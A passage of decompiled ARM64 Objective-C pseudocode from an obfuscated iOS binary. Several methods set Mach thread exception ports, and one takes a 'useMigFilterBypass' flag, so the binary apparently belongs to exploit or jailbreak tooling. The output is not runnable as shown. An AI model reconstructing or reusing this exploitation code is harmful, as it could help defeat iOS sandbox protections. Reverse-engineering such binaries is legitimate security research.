    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20) = 0x101fa5ab0;  /* 0x1013d6f44 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x8) = t_696c;  /* 0x1013d6f44 */
    id r_6f50 = [0xc2000000 appendFormat:0x1c3fa2000];  /* 0x1013d6f50 */
    uint64_t t_6f60 = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d6f60 */
    uint64_t t_6f6c = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20 - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d6f6c */
    uint64_t t_6f78 = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d6f78 */
    _objc_release(0xc2000000);  /* 0x1013d6f80 */
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013d6fc0;  /* 0x1013d6f98 */
L_1013d6f9c:;
    return ((*(uint64_t *)(frame + 0xc1fffcf0)) == (*(uint64_t *)(0x1c3fa1000)) ? 1 : 0);  /* 0x1013d6fbc */
L_1013d6fc0:;
    ___stack_chk_fail(((*(uint64_t *)(frame + 0xc1fffcf0)) == (*(uint64_t *)(0x1c3fa1000)) ? 1 : 0), 0xc2000000, 0x1c3fa2000);  /* 0x1013d6fc0 */
    goto L_1013d7138;  /* 0x1013d6fc4 */
L_1013d6fc8:;
    *(uint64_t *)(frame + 0xc1fffe74) = 0x1;  /* 0x1013d6fd4 */
    goto *(*(uint64_t *)((*(uint64_t *)(0xc2000000 + 0x40)) + 0x1));  /* unresolved indirect jump */  /* 0x1013d6fe4 */
    uint64_t t_6fec = (uint64_t)_objc_begin_catch(0, 0xc2000000, 0x1c3fa2000);  /* 0x1013d6fec */
    uint64_t t_6ff4 = (uint64_t)_objc_retainAutoreleasedReturnValue(t_6fec);  /* 0x1013d6ff4 */
    id r_7004 = [t_6ff4 name:0x1c3fa2000];  /* 0x1013d7004 */
    uint64_t t_700c = (uint64_t)_objc_retainAutoreleasedReturnValue(r_7004);  /* 0x1013d700c */
    id r_7020 = [t_6ff4 reason:0x1c3fa2000];  /* 0x1013d7020 */
    uint64_t t_7028 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_7020);  /* 0x1013d7028 */
    *(uint64_t *)((frame + 0x0) + -0x10) = t_700c;  /* 0x1013d7038 */
    *(uint64_t *)((frame + 0x0) + -0x8) = t_7028;  /* 0x1013d7038 */
    id r_704c = objc_msgSend(*(uint64_t *)(frame + 0xc1fffda0), 0);  /* 0x1013d704c */
    _objc_release(t_7028);  /* 0x1013d7058 */
    _objc_release(t_700c);  /* 0x1013d7060 */
    _objc_release(t_6ff4);  /* 0x1013d7068 */
    _objc_end_catch(0, 0, 0x1c3fa1000);  /* 0x1013d706c */
    goto L_1013d6b2c;  /* 0x1013d707c */
L_1013d7080:;
    goto L_1013d7138;  /* 0x1013d7080 */
L_1013d7084:;
    *(uint64_t *)(frame + 0xc1fffde4) = (0 == 0xc2000000 ? 1 : 0);  /* 0x1013d7090 */
    if ((0 == 0xc2000000 ) goto L_1013bcce8;  /* 0x1013d70a0 */
    goto L_1013bcce0;  /* 0x1013d70a0 */
    uint64_t t_70a8 = (uint64_t)_objc_begin_catch(0, 0, 0x1c3fa1000);  /* 0x1013d70a8 */
    uint64_t t_70b0 = (uint64_t)_objc_retainAutoreleasedReturnValue(t_70a8);  /* 0x1013d70b0 */
    id r_70c0 = [t_70b0 name:0x1c3fa1000];  /* 0x1013d70c0 */
    uint64_t t_70c8 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_70c0);  /* 0x1013d70c8 */
    id r_70dc = [t_70b0 reason:0x1c3fa1000];  /* 0x1013d70dc */
    uint64_t t_70e4 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_70dc);  /* 0x1013d70e4 */
    *(uint64_t *)((frame + 0x0) + -0x10) = t_70c8;  /* 0x1013d70f4 */
    *(uint64_t *)((frame + 0x0) + -0x8) = t_70e4;  /* 0x1013d70f4 */
    id r_7104 = [*(uint64_t *)(frame + 0xc1fffdb0) appendFormat:0x1c3fa2000];  /* 0x1013d7104 */
    _objc_release(t_70e4);  /* 0x1013d7110 */
    _objc_release(t_70c8);  /* 0x1013d7118 */
    _objc_release(t_70b0);  /* 0x1013d7120 */
    _objc_end_catch(0, @selector(appendFormat:), 0x1c3fa2000);  /* 0x1013d7124 */
    goto L_1013d6ed4;  /* 0x1013d7134 */
L_1013d7138:;
    _objc_end_catch(0, @selector(appendFormat:), 0x1c3fa2000);  /* 0x1013d713c */
    goto L_1013d7148;  /* 0x1013d7140 */
L_1013d7144:;
L_1013d7148:;
    uint64_t t_7150 = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d7150 */
    uint64_t t_715c = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20 - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d715c */
    uint64_t t_7168 = (uint64_t)__Block_object_dispose((frame + 0xc1fffcf0) - 0x20, 0xc2000000, 0x1c3fa2000);  /* 0x1013d7168 */
    __Unwind_Resume(0, 0xc2000000, 0x1c3fa2000);  /* 0x1013d7170 */
}

- (void)vL2dQ6mF8s:(unsigned long long)vL2dQ6mF8s originalActions:(unsigned long long)originalActions
{
    uint8_t frame[0x70];
    uint64_t v12_73e0;
    uint64_t v12_7424;
L_1013d730c:;
    *(uint64_t *)(frame + 0x64) = 0x101fa5ae0;  /* 0x1013d7318 */
    *(uint64_t *)(frame + 0x60) = (vL2dQ6mF8s == 0x0 ? 1 : 0);  /* 0x1013d7324 */
    *(uint64_t *)(frame + 0x54) = 0x101fa5af0;  /* 0x1013d7334 */
    *(uint64_t *)(frame + 0x44) = 0x101fa2ae0;  /* 0x1013d7340 */
    *(uint64_t *)(frame + 0x40) = 0x245;  /* 0x1013d7348 */
    *(uint64_t *)(frame + 0x34) = 0x101fa5b00;  /* 0x1013d7354 */
    *(uint64_t *)(frame + 0x24) = 0x101fa5b10;  /* 0x1013d7360 */
    *(uint64_t *)(frame + 0x14) = 0x101fa5b20;  /* 0x1013d736c */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013d7370 */
    *(uint64_t *)(frame + 0x0) = 0x248;  /* 0x1013d7378 */
    if ((vL2dQ6mF8s == 0x0 ) goto L_1013d744c;  /* 0x1013d7380 */
    goto L_1013d7384;  /* 0x1013d7380 */
    *(uint64_t *)(frame + 0x50) = ((*(int32_t *)(0x102083000 + 0xdc0)) > 0x0 ? 1 : 0);  /* 0x1013d7394 */
    if (((*(int32_t *)(0x102083000 + 0xdc0)) > 0x0 ) goto L_1013d73c4;  /* 0x1013d73ac */
    goto L_1013d73b0;  /* 0x1013d73ac */
    *(uint64_t *)(*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) = vL2dQ6mF8s;  /* 0x1013d73b4 */
    *(uint64_t *)((*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) + 0x8) = originalActions;  /* 0x1013d73b4 */
    *(uint64_t *)(0x102083000 + 0xdc0) = (*(int32_t *)(0x102083000 + 0xdc0)) + 0x1;  /* 0x1013d73bc */
    goto L_1013d744c;  /* 0x1013d73c0 */
L_1013d73c4:;
    *(uint64_t *)(frame + 0x20) = ((*(uint64_t *)((*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) + 0x0)) == vL2dQ6mF8s ? 1 : 0);  /* 0x1013d73d8 */
    uint64_t v12_73e0 = dispatch_table_101fa5b10[((*(uint64_t *)((*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) + 0x0)) == vL2dQ6mF8s ? 1 : 0)];  /* 0x1013d73e0 */
    goto *(v12_73e0);  /* unresolved indirect jump */  /* 0x1013d73e8 */
    *(uint64_t *)(frame + 0x30) = (0x1 == (*(int32_t *)(0x102083000 + 0xdc0)) + 0x1 ? 1 : 0);  /* 0x1013d73f8 */
    if ((0x1 == (*(int32_t *)(0x102083000 + 0xdc0)) + 0x1 ) goto L_1013d7430;  /* 0x1013d7408 */
    goto L_1013d740c;  /* 0x1013d7408 */
    *(uint64_t *)(frame + 0x20) = ((*(uint64_t *)((*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) + 0x10)) == vL2dQ6mF8s ? 1 : 0);  /* 0x1013d741c */
    uint64_t v12_7424 = dispatch_table_101fa5b10[((*(uint64_t *)((*(int32_t *)(0x102083000 + 0xdc0) + 0x102083dc8) + 0x10)) == vL2dQ6mF8s ? 1 : 0)];  /* 0x1013d7424 */
    goto *(v12_7424);  /* unresolved indirect jump */  /* 0x1013d742c */
    *(uint64_t *)(frame + 0x10) = ((*(int32_t *)(0x102083000 + 0xdc0)) + 0x1 > 0xf ? 1 : 0);  /* 0x1013d7438 */
    if (((*(int32_t *)(0x102083000 + 0xdc0)) + 0x1 > 0xf ) goto L_1013d744c;  /* 0x1013d7448 */
    goto L_1013d73b0;  /* 0x1013d7448 */
L_1013d744c:;
    return self;  /* 0x1013d7450 */
}

- (void)rP9hC4yT7k
{
    uint8_t frame[0x20];
L_1013d7454:;
    goto L_1018dae44;  /* 0x1013d7460 */
}

- (void)xM3vJ8nD5q:(unsigned long long)xM3vJ8nD5q
{
    uint8_t frame[0x80];
    uint64_t t_7568;
L_1013d7464:;
    *(uint64_t *)(frame + 0x44) = 0x101fa5b30;  /* 0x1013d7484 */
    *(uint64_t *)(frame + 0x40) = ((*(uint32_t *)(0x102083000 + 0xdc0)) > 0x0 ? 1 : 0);  /* 0x1013d7498 */
    *(uint64_t *)(frame + 0x34) = 0x101fa2ae0;  /* 0x1013d74a8 */
    *(uint64_t *)(frame + 0x30) = 0x24b;  /* 0x1013d74b0 */
    *(uint64_t *)(frame + 0x24) = 0x101fa5b40;  /* 0x1013d74bc */
    *(uint64_t *)(frame + 0x14) = 0x101fa2ae0;  /* 0x1013d74c0 */
    *(uint64_t *)(frame + 0x10) = 0x24d;  /* 0x1013d74c8 */
    *(uint64_t *)(frame + 0x4) = 0x101fa5b50;  /* 0x1013d74d4 */
    if (((*(uint32_t *)(0x102083000 + 0xdc0)) > 0x0 ) goto L_1013d74e0;  /* 0x1013d74dc */
    goto L_1013d7590;  /* 0x1013d74dc */
    /* 0x1013d74fc: ccmp x10, x2, #0, ne */
    *(uint64_t *)(frame + 0x20) = (xM3vJ8nD5q == 0x0 ? 1 : 0);  /* 0x1013d7504 */
    if ((xM3vJ8nD5q == 0x0 ) goto L_1013d7518;  /* 0x1013d7514 */
    goto L_1013d7560;  /* 0x1013d7514 */
    *(uint64_t *)(frame + 0x0) = (0x1 < (*(uint32_t *)(0x102083000 + 0xdc0)) ? 1 : 0);  /* 0x1013d7524 */
    if ((0x1 < (*(uint32_t *)(0x102083000 + 0xdc0)) ) goto L_1013d7538;  /* 0x1013d7534 */
    goto L_1013d7590;  /* 0x1013d7534 */
    /* 0x1013d7544: ccmp x10, x19, #0, ne */
    *(uint64_t *)(frame + 0x20) = (xM3vJ8nD5q == 0x0 ? 1 : 0);  /* 0x1013d754c */
    if ((xM3vJ8nD5q == 0x0 ) goto L_1013d7518;  /* 0x1013d755c */
    goto L_1013d7560;  /* 0x1013d755c */
    uint64_t t_7568 = sub_1013d75a8(0x58, 0, xM3vJ8nD5q, a3, a4, a5);  /* 0x1013d7568 */
    *(uint64_t *)(frame + 0x0) = (0x2 < (*(uint32_t *)(0x102083000 + 0xdc0)) ? 1 : 0);  /* 0x1013d757c */
    if ((0x2 < (*(uint32_t *)(0x102083000 + 0xdc0)) ) goto L_1013d7538;  /* 0x1013d758c */
    goto L_1013d7590;  /* 0x1013d758c */
    *(uint64_t *)(0x102083000 + 0xdc0) = 0;  /* 0x1013d7590 */
    return t_7568;  /* 0x1013d75a4 */
}

- (BOOL)gW6kR2pL9c:(unsigned long long)gW6kR2pL9c exceptionPort:(unsigned int)exceptionPort stage:(const char *)stage
{
    uint8_t frame[0x70];
    uint64_t t_76c8;
    uint64_t t_7724;
    uint64_t t_7734;
    uint64_t t_773c;
    uint64_t t_7764;
    uint64_t t_7770;
    uint64_t t_777c;
    uint64_t t_778c;
L_1013d769c:;
    *(uint64_t *)(frame + 0x34) = 0x101fa5b70;  /* 0x1013d76c4 */
    uint64_t t_76c8 = sub_101418eec(gW6kR2pL9c, a1, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d76c8 */
    *(uint64_t *)(frame + 0x30) = (t_76c8 == 0x0 ? 1 : 0);  /* 0x1013d76dc */
    *(uint64_t *)(frame + 0x24) = 0x101fa2ae0;  /* 0x1013d76e8 */
    *(uint64_t *)(frame + 0x20) = 0x251;  /* 0x1013d76f0 */
    *(uint64_t *)(frame + 0x14) = 0x101fa5b80;  /* 0x1013d76fc */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013d7700 */
    *(uint64_t *)(frame + 0x0) = 0x253;  /* 0x1013d7708 */
    if ((t_76c8 == 0x0 ) goto L_1013d7730;  /* 0x1013d7710 */
    goto L_1013d7714;  /* 0x1013d7710 */
    uint64_t t_7724 = sub_1013e5c94((t_76c8 & 0x58) + (t_76c8 | 0x58), a1, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d7724 */
    goto L_1013d7734;  /* 0x1013d772c */
L_1013d7730:;
L_1013d7734:;
    uint64_t t_7734 = sub_101419098(t_7724, a1, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d7734 */
    uint64_t t_773c = sub_1013c8a70(t_7734, exceptionPort, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d773c */
    *(uint64_t *)(frame + 0x10) = 0x1;  /* 0x1013d7748 */
    goto L_1013d77ac;  /* dispatch[1] */  /* 0x1013d7758 */
    uint64_t t_7764 = sub_1013e5c94(0x180, exceptionPort, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d7764 */
    uint64_t t_7770 = sub_1013e5cc4(0x18c, exceptionPort, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d7770 */
    uint64_t t_777c = sub_1013e5cc4(0x188, exceptionPort, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d777c */
    uint64_t t_778c = sub_1013d77c4(t_7764, t_773c, gW6kR2pL9c, exceptionPort, stage, a5);  /* 0x1013d778c */
    goto L_1013d77b0;  /* 0x1013d77a8 */
L_1013d77ac:;
L_1013d77b0:;
    return 0x0;  /* 0x1013d77c0 */
}

- (BOOL)dN4tV7mH3x:(unsigned long long)dN4tV7mH3x exceptionPort:(unsigned int)exceptionPort exceptionMask:(unsigned int)exceptionMask
{
    uint8_t frame[0xb0];
    uint64_t r_7a10;
    uint64_t t_78d0;
    uint64_t t_78d8;
    uint64_t t_796c;
    uint64_t t_7994;
    uint64_t t_79c8;
    uint64_t t_79e4;
    uint64_t t_7a1c;
    uint64_t t_7a28;
L_1013d788c:;
    *(uint64_t *)(frame + 0x74) = 0x101fa5bb0;  /* 0x1013d78b8 */
    uint64_t t_78d0 = (uint64_t)_thread_set_exception_ports(self->_dummyThreadMach, exceptionMask, exceptionPort, 0x80000002, 0x6);  /* 0x1013d78d0 */
    uint64_t t_78d8 = sub_101418eec(dN4tV7mH3x, exceptionMask, exceptionPort, 0x80000002, 0x6, a5);  /* 0x1013d78d8 */
    *(uint64_t *)(frame + 0x70) = (t_78d8 == 0x0 ? 1 : 0);  /* 0x1013d78f4 */
    *(uint64_t *)(frame + 0x64) = 0x101fa2ae0;  /* 0x1013d7900 */
    *(uint64_t *)(frame + 0x60) = 0x258;  /* 0x1013d7908 */
    *(uint64_t *)(frame + 0x54) = 0x101fa5bc0;  /* 0x1013d7914 */
    *(uint64_t *)(frame + 0x44) = 0x101fa2ae0;  /* 0x1013d7918 */
    *(uint64_t *)(frame + 0x40) = 0x25a;  /* 0x1013d7920 */
    *(uint64_t *)(frame + 0x34) = 0x101fa5bd0;  /* 0x1013d792c */
    *(uint64_t *)(frame + 0x24) = 0x101fa5be0;  /* 0x1013d7938 */
    *(uint64_t *)(frame + 0x14) = 0x101fa5bf0;  /* 0x1013d7944 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013d7948 */
    *(uint64_t *)(frame + 0x0) = 0x25e;  /* 0x1013d7950 */
    if ((t_78d8 == 0x0 ) goto L_1013d79a0;  /* 0x1013d7958 */
    goto L_1013d795c;  /* 0x1013d7958 */
    uint64_t t_796c = sub_1013e5c94((t_78d8 ^ 0x58) + (t_78d8 & 0x58), exceptionMask, exceptionPort, 0x80000002, 0x6, a5);  /* 0x1013d796c */
    *(uint64_t *)(frame + 0x50) = (x22 == 0x0 ? 1 : 0);  /* 0x1013d797c */
    if ((x22 == 0x0 ) goto L_1013d79c0;  /* 0x1013d798c */
    goto L_1013d7990;  /* 0x1013d798c */
    uint64_t t_7994 = sub_1013e5c94(x22 + 0x58, exceptionMask, exceptionPort, 0x80000002, 0x6, a5);  /* 0x1013d7994 */
    goto L_1013d79c4;  /* 0x1013d799c */
L_1013d79a0:;
    *(uint64_t *)(frame + 0x50) = (t_7994 == 0x0 ? 1 : 0);  /* 0x1013d79ac */
    if ((t_7994 == 0x0 ) goto L_1013d79c0;  /* 0x1013d79bc */
    goto L_1013d7990;  /* 0x1013d79bc */
L_1013d79c4:;
    uint64_t t_79c8 = sub_1013e7380(t_78d8, exceptionMask, exceptionPort, 0x80000002, 0x6, a5);  /* 0x1013d79c8 */
    *(uint64_t *)(frame + 0x30) = t_79c8;  /* 0x1013d79cc */
    goto *(dispatch_101fa5bd0[t_79c8]);  /* table 101fa5bd0, 64 entries; first: 0x1013d7a40, 0x1013d79e0, 0x1013d7a40, 0x1013d79fc, 0x1013d7a40, 0x1013d7a58 ... */  /* 0x1013d79dc */
    uint64_t t_79e4 = sub_1013e7380(0x0, exceptionMask, exceptionPort, 0x80000002, 0x6, a5);  /* 0x1013d79e4 */
    *(uint64_t *)(frame + 0x20) = t_79e4;  /* 0x1013d79e8 */
    goto *(dispatch_101fa5be0[t_79e4]);  /* table 101fa5be0, 64 entries; first: 0x1013d7a40, 0x1013d79fc, 0x1013d7a40, 0x1013d7a58, 0x1013d917c, 0x1013d7db0 ... */  /* 0x1013d79f8 */
    id r_7a10 = [self vL2dQ6mF8s:t_78d8 originalActions:0x0];  /* 0x1013d7a10 */
    uint64_t t_7a1c = sub_1013d75a8(t_78d8 + 0x58, 0x0, t_78d8, 0x0, 0x6, a5);  /* 0x1013d7a1c */
    uint64_t t_7a28 = sub_1013e5c94(t_78d8 + 0x58, 0x0, t_78d8, 0x0, 0x6, a5);  /* 0x1013d7a28 */
    *(uint64_t *)(frame + 0x10) = t_7a1c;  /* 0x1013d7a2c */
    goto *(dispatch_101fa5bf0[t_7a1c]);  /* table 101fa5bf0, 64 entries; first: 0x1013d7a40, 0x1013d7a58, 0x1013d917c, 0x1013d7db0, 0x1013d9300, 0x1013d91f8 ... */  /* 0x1013d7a3c */
    return 0x0;  /* 0x1013d7a54 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013d7a7c;  /* 0x1013d7a74 */
L_1013d7a78:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013d7a78 */
L_1013d7a7c:;
    goto L_1013d77c4;  /* 0x1013d7a7c */
}

- (BOOL)sQ8cF5yK2v:(unsigned int)sQ8cF5yK2v forThread:(unsigned long long)forThread useMigFilterBypass:(BOOL)useMigFilterBypass
{
    uint8_t frame[0x460];
    uint64_t r_91b0;
    uint64_t r_959c;
    uint64_t r_99f0;
    uint64_t r_9a24;
    uint64_t r_9a50;
    uint64_t r_9a80;
    uint64_t r_9b7c;
    uint64_t t_91c0;
    uint64_t t_91d4;
    uint64_t t_9210;
    uint64_t t_9240;
    uint64_t t_9264;
    uint64_t t_926c;
    uint64_t t_92d0;
    uint64_t t_94a4;
    uint64_t t_94d4;
    uint64_t t_9524;
    uint64_t t_953c;
    uint64_t t_9544;
    uint64_t t_9584;
    uint64_t t_95b4;
    uint64_t t_95e0;
    uint64_t t_9630;
    uint64_t t_9664;
    uint64_t t_969c;
    uint64_t t_96dc;
    uint64_t t_9708;
    uint64_t t_9770;
    uint64_t t_97d8;
    uint64_t t_9854;
    uint64_t t_9884;
    uint64_t t_989c;
    uint64_t t_98e8;
    uint64_t t_98f0;
    uint64_t t_9904;
    uint64_t t_995c;
    uint64_t t_9968;
    uint64_t t_9984;
    uint64_t t_9998;
    uint64_t t_99a0;
    uint64_t t_99a8;
    uint64_t t_99c8;
    uint64_t t_9acc;
    uint64_t t_9b64;
    uint64_t v8_9420;
    uint64_t v9_9398;
L_1013d7a80:;
    *(uint64_t *)(frame + 0x48) = useMigFilterBypass;  /* 0x1013d7aa8 */
    *(uint64_t *)(frame + 0x50) = sQ8cF5yK2v;  /* 0x1013d7aa8 */
    *(uint64_t *)(frame + 0x40) = forThread;  /* 0x1013d7aac */
    *(uint64_t *)(frame + 0x430) = 0x101fa5c00;  /* 0x1013d7ac0 */
    *(uint64_t *)(frame + 0x42c) = ((*(uint32_t *)(0x102083f64)) == 0x0 ? 1 : 0);  /* 0x1013d7ad8 */
    *(uint64_t *)(frame + 0x420) = 0x101fa2ae0;  /* 0x1013d7aec */
    *(uint64_t *)(frame + 0x41c) = 0x260;  /* 0x1013d7af4 */
    *(uint64_t *)(frame + 0x410) = 0x101fa5c10;  /* 0x1013d7b08 */
    *(uint64_t *)(frame + 0x400) = 0x101fa5c20;  /* 0x1013d7b0c */
    *(uint64_t *)(frame + 0x3f0) = 0x101fa5c30;  /* 0x1013d7b18 */
    *(uint64_t *)(frame + 0x3e0) = 0x101fa2ae0;  /* 0x1013d7b1c */
    *(uint64_t *)(frame + 0x3dc) = 0x29b;  /* 0x1013d7b24 */
    *(uint64_t *)(frame + 0x3d0) = 0x101fa5c40;  /* 0x1013d7b30 */
    *(uint64_t *)(frame + 0x3c0) = 0x101fa2ae0;  /* 0x1013d7b34 */
    *(uint64_t *)(frame + 0x3bc) = 0x29b;  /* 0x1013d7b38 */
    *(uint64_t *)(frame + 0x3b0) = 0x101fa5c50;  /* 0x1013d7b44 */
    *(uint64_t *)(frame + 0x3a0) = 0x101fa2ae0;  /* 0x1013d7b48 */
    *(uint64_t *)(frame + 0x39c) = 0x29a;  /* 0x1013d7b50 */
    *(uint64_t *)(frame + 0x390) = 0x101fa5c60;  /* 0x1013d7b5c */
    *(uint64_t *)(frame + 0x380) = 0x101fa5c70;  /* 0x1013d7b68 */
    *(uint64_t *)(frame + 0x370) = 0x101fa2ae0;  /* 0x1013d7b6c */
    *(uint64_t *)(frame + 0x36c) = 0x26c;  /* 0x1013d7b74 */
    *(uint64_t *)(frame + 0x360) = 0x101fa2ae0;  /* 0x1013d7b78 */
    *(uint64_t *)(frame + 0x35c) = 0x26c;  /* 0x1013d7b7c */
    *(uint64_t *)(frame + 0x350) = 0x101fa2ae0;  /* 0x1013d7b80 */
    *(uint64_t *)(frame + 0x34c) = 0x26e;  /* 0x1013d7b88 */
    *(uint64_t *)(frame + 0x33c) = 0x26e;  /* 0x1013d7b8c */
    *(uint64_t *)(frame + 0x330) = 0x101fa5c80;  /* 0x1013d7b98 */
    *(uint64_t *)(frame + 0x320) = 0x101fa5c90;  /* 0x1013d7ba4 */
    *(uint64_t *)(frame + 0x340) = 0x101fa2ae0;  /* 0x1013d7bb0 */
    *(uint64_t *)(frame + 0x310) = 0x101fa5ca0;  /* 0x1013d7bb4 */
    *(uint64_t *)(frame + 0x300) = 0x101fa2ae0;  /* 0x1013d7bb8 */
    *(uint64_t *)(frame + 0x2fc) = 0x29a;  /* 0x1013d7bbc */
    *(uint64_t *)(frame + 0x2f0) = 0x101fa2ae0;  /* 0x1013d7bc0 */
    *(uint64_t *)(frame + 0x2ec) = 0x273;  /* 0x1013d7bc8 */
    *(uint64_t *)(frame + 0x2e0) = 0x101fa5cb0;  /* 0x1013d7bd4 */
    *(uint64_t *)(frame + 0x2d0) = 0x101fa2ae0;  /* 0x1013d7bd8 */
    *(uint64_t *)(frame + 0x2cc) = 0x29a;  /* 0x1013d7bdc */
    *(uint64_t *)(frame + 0x2c0) = 0x101fa5cc0;  /* 0x1013d7be8 */
    *(uint64_t *)(frame + 0x2b0) = 0x101fa2ae0;  /* 0x1013d7bec */
    *(uint64_t *)(frame + 0x2ac) = 0x277;  /* 0x1013d7bf4 */
    *(uint64_t *)(frame + 0x2a0) = 0x101fa2ae0;  /* 0x1013d7bf8 */
    *(uint64_t *)(frame + 0x29c) = 0x278;  /* 0x1013d7c00 */
    *(uint64_t *)(frame + 0x290) = 0x101fa5cd0;  /* 0x1013d7c0c */
    *(uint64_t *)(frame + 0x280) = 0x101fa5ce0;  /* 0x1013d7c18 */
    *(uint64_t *)(frame + 0x270) = 0x101fa5cf0;  /* 0x1013d7c24 */
    *(uint64_t *)(frame + 0x260) = 0x101fa2ae0;  /* 0x1013d7c28 */
    *(uint64_t *)(frame + 0x25c) = 0x27c;  /* 0x1013d7c30 */
    *(uint64_t *)(frame + 0x250) = 0x101fa5d00;  /* 0x1013d7c3c */
    *(uint64_t *)(frame + 0x240) = 0x101fa5d10;  /* 0x1013d7c48 */
    *(uint64_t *)(frame + 0x230) = 0x101fa2ae0;  /* 0x1013d7c4c */
    *(uint64_t *)(frame + 0x22c) = 0x27f;  /* 0x1013d7c54 */
    *(uint64_t *)(frame + 0x220) = 0x101fa5d20;  /* 0x1013d7c60 */
    *(uint64_t *)(frame + 0x210) = 0x101fa5d30;  /* 0x1013d7c6c */
    *(uint64_t *)(frame + 0x200) = 0x101fa2ae0;  /* 0x1013d7c70 */
    *(uint64_t *)(frame + 0x1fc) = 0x282;  /* 0x1013d7c78 */
    *(uint64_t *)(frame + 0x1f0) = 0x101fa5d40;  /* 0x1013d7c84 */
    *(uint64_t *)(frame + 0x1e0) = 0x101fa5d50;  /* 0x1013d7c90 */
    *(uint64_t *)(frame + 0x1d0) = 0x101fa2ae0;  /* 0x1013d7c94 */
    *(uint64_t *)(frame + 0x1cc) = 0x292;  /* 0x1013d7c9c */
    *(uint64_t *)(frame + 0x1c0) = 0x101fa5d60;  /* 0x1013d7ca8 */
    *(uint64_t *)(frame + 0x1b0) = 0x101fa2ae0;  /* 0x1013d7cac */
    *(uint64_t *)(frame + 0x1ac) = 0x287;  /* 0x1013d7cb4 */
    *(uint64_t *)(frame + 0x1a0) = 0x101fa5d70;  /* 0x1013d7cc0 */
    *(uint64_t *)(frame + 0x190) = 0x101fa2ae0;  /* 0x1013d7cc4 */
    *(uint64_t *)(frame + 0x18c) = 0x289;  /* 0x1013d7ccc */
    *(uint64_t *)(frame + 0x180) = 0x101fa5d80;  /* 0x1013d7cd8 */
    *(uint64_t *)(frame + 0x170) = 0x101fa5d90;  /* 0x1013d7ce4 */
    *(uint64_t *)(frame + 0x160) = 0x101fa5da0;  /* 0x1013d7cf0 */
    *(uint64_t *)(frame + 0x150) = 0x101fa2ae0;  /* 0x1013d7cf4 */
    *(uint64_t *)(frame + 0x14c) = 0x28e;  /* 0x1013d7cfc */
    *(uint64_t *)(frame + 0x13c) = 0x28e;  /* 0x1013d7d00 */
    *(uint64_t *)(frame + 0x130) = 0x101fa5db0;  /* 0x1013d7d0c */
    *(uint64_t *)(frame + 0x120) = 0x101fa5dc0;  /* 0x1013d7d18 */
    *(uint64_t *)(frame + 0x110) = 0x101fa5dd0;  /* 0x1013d7d24 */
    *(uint64_t *)(frame + 0x140) = 0x101fa2ae0;  /* 0x1013d7d30 */
    *(uint64_t *)(frame + 0x100) = 0x101fa5de0;  /* 0x1013d7d34 */
    *(uint64_t *)(frame + 0xf0) = 0x101fa5df0;  /* 0x1013d7d40 */
    *(uint64_t *)(frame + 0xdc) = 0x294;  /* 0x1013d7d48 */
    *(uint64_t *)(frame + 0xd0) = 0x101fa5e00;  /* 0x1013d7d54 */
    *(uint64_t *)(frame + 0xe0) = 0x101fa2ae0;  /* 0x1013d7d60 */
    *(uint64_t *)(frame + 0xc0) = 0x101fa5e10;  /* 0x1013d7d64 */
    *(uint64_t *)(frame + 0xb0) = 0x101fa5e20;  /* 0x1013d7d70 */
    *(uint64_t *)(frame + 0xa0) = 0x101fa2ae0;  /* 0x1013d7d74 */
    *(uint64_t *)(frame + 0x9c) = 0x298;  /* 0x1013d7d7c */
    *(uint64_t *)(frame + 0x90) = 0x101fa5e30;  /* 0x1013d7d88 */
    *(uint64_t *)(frame + 0x80) = 0x101fa2ae0;  /* 0x1013d7d8c */
    *(uint64_t *)(frame + 0x7c) = 0x29a;  /* 0x1013d7d90 */
    *(uint64_t *)(frame + 0x70) = 0x101fa2ae0;  /* 0x1013d7d94 */
    *(uint64_t *)(frame + 0x6c) = 0x29b;  /* 0x1013d7d98 */
    *(uint64_t *)(frame + 0x60) = 0x101fa2ae0;  /* 0x1013d7d9c */
    *(uint64_t *)(frame + 0x5c) = 0x29c;  /* 0x1013d7da4 */
    if (((*(uint32_t *)(0x102083f64)) == 0x0 ) goto L_1013d7db0;  /* 0x1013d7dac */
    goto L_1013d917c;  /* 0x1013d7dac */
    *(uint8_t *)(0x101fa2240) = 0x6f;  /* 0x1013d7dd0 */
    *(uint8_t *)(0x101fa2240 + 0x1) = 0x9d;  /* 0x1013d7de8 */
